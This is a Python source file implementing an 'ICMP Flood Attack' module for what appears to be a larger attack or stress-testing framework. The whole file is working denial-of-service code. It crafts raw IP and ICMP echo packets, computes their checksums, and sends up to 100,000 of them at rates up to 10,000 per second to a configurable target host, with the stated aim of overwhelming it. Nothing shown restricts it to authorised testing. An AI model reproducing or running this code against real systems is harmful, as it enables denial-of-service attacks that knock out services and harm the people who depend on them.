#!/usr/bin/env python3
"""
ICMP Flood Attack Module
Sends ICMP echo requests to overwhelm the target
"""

import time
import random
import socket
import struct
from typing import Dict, Any
from .base_attack import BaseAttack

class ICMPFloodAttack(BaseAttack):
    """ICMP Flood Attack Implementation"""
    
    def __init__(self):
        super().__init__()
    
    def get_name(self) -> str:
        return "ICMP Flood Attack"
    
    def get_description(self) -> str:
        return "Sends ICMP echo requests to overwhelm the target with ping traffic"
    
    def get_parameters(self) -> Dict[str, Any]:
        return {
            'packet_count': {
                'type': 'int',
                'default': 10000,
                'min': 1000,
                'max': 100000,
                'description': 'Number of ICMP packets to send'
            },
            'packet_rate': {
                'type': 'int',
                'default': 1000,
                'min': 100,
                'max': 10000,
                'description': 'Packets per second'
            },
            'payload_size': {
                'type': 'int',
                'default': 56,
                'min': 0,
                'max': 1400,
                'description': 'Payload size in bytes'
            }
        }
    
    def _execute_attack(self) -> None:
        """Execute ICMP flood attack"""
        try:
            # Get parameters
            packet_count = self.params.get('packet_count', 10000)
            packet_rate = self.params.get('packet_rate', 1000)
            payload_size = self.params.get('payload_size', 56)
            
            # Calculate delay between packets
            delay = 1.0 / packet_rate if packet_rate > 0 else 0.001
            
            # Create raw socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            
            try:
                # Create and send packets
                for i in range(packet_count):
                    if not self.is_running:
                        break
                    
                    # Create ICMP packet
                    packet = self._create_icmp_packet(payload_size)
                    
                    # Send packet
                    sock.sendto(packet, (self.target['host'], 0))
                    
                    # Update statistics
                    self._update_stats(packets=1, bytes=len(packet))
                    
                    # Add delay
                    if delay > 0:
                        time.sleep(delay)
                        
            finally:
                sock.close()
                
        except Exception as e:
            self._add_error(f"ICMP flood execution error: {str(e)}")
    
    def _create_icmp_packet(self, payload_size: int) -> bytes:
        """Create ICMP echo request packet"""
        # IP header
        ip_header = struct.pack('!BBHHHBBH4s4s',
            69,                     # Version and header length
            0,                      # Type of service
            28 + payload_size,      # Total length
            0,                      # Identification
            0,                      # Flags and fragment offset
            255,                    # Time to live
            1,                      # Protocol (ICMP)
            0,                      # Checksum
            socket.inet_aton(self._get_local_ip()),  # Source IP
            socket.inet_aton(self.target['host'])    # Destination IP
        )
        
        # ICMP header (Echo Request)
        icmp_type = 8  # Echo Request
        icmp_code = 0
        icmp_id = random.randint(1, 65535)
        icmp_seq = random.randint(1, 65535)
        
        icmp_header = struct.pack('!BBHHH',
            icmp_type,              # Type
            icmp_code,              # Code
            0,                      # Checksum
            icmp_id,                # Identifier
            icmp_seq                # Sequence number
        )
        
        # Payload
        payload = bytes(random.getrandbits(8) for _ in range(payload_size))
        
        # Calculate ICMP checksum
        icmp_data = icmp_header + payload
        icmp_checksum = self._calculate_checksum(icmp_data)
        
        # Rebuild ICMP header with checksum
        icmp_header = struct.pack('!BBHHH',
            icmp_type, icmp_code, icmp_checksum, icmp_id, icmp_seq
        )
        
        # Combine all parts
        packet = ip_header + icmp_header + payload
        
        # Calculate and set IP checksum
        ip_checksum = self._calculate_checksum(ip_header)
        packet = packet[:10] + struct.pack('!H', ip_checksum) + packet[12:]
        
        return packet
    
    def _calculate_checksum(self, data: bytes) -> int:
        """Calculate checksum"""
        if len(data) % 2 == 1:
            data += b'\x00'
        
        checksum = 0
        for i in range(0, len(data), 2):
            checksum += struct.unpack('!H', data[i:i+2])[0]
        
        checksum = (checksum >> 16) + (checksum & 0xffff)
        checksum += checksum >> 16
        return ~checksum & 0xffff
    
    def _get_local_ip(self) -> str:
        """Get local IP address"""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            local_ip = s.getsockname()[0]
            s.close()
            return local_ip
        except:
            return "127.0.0.1"
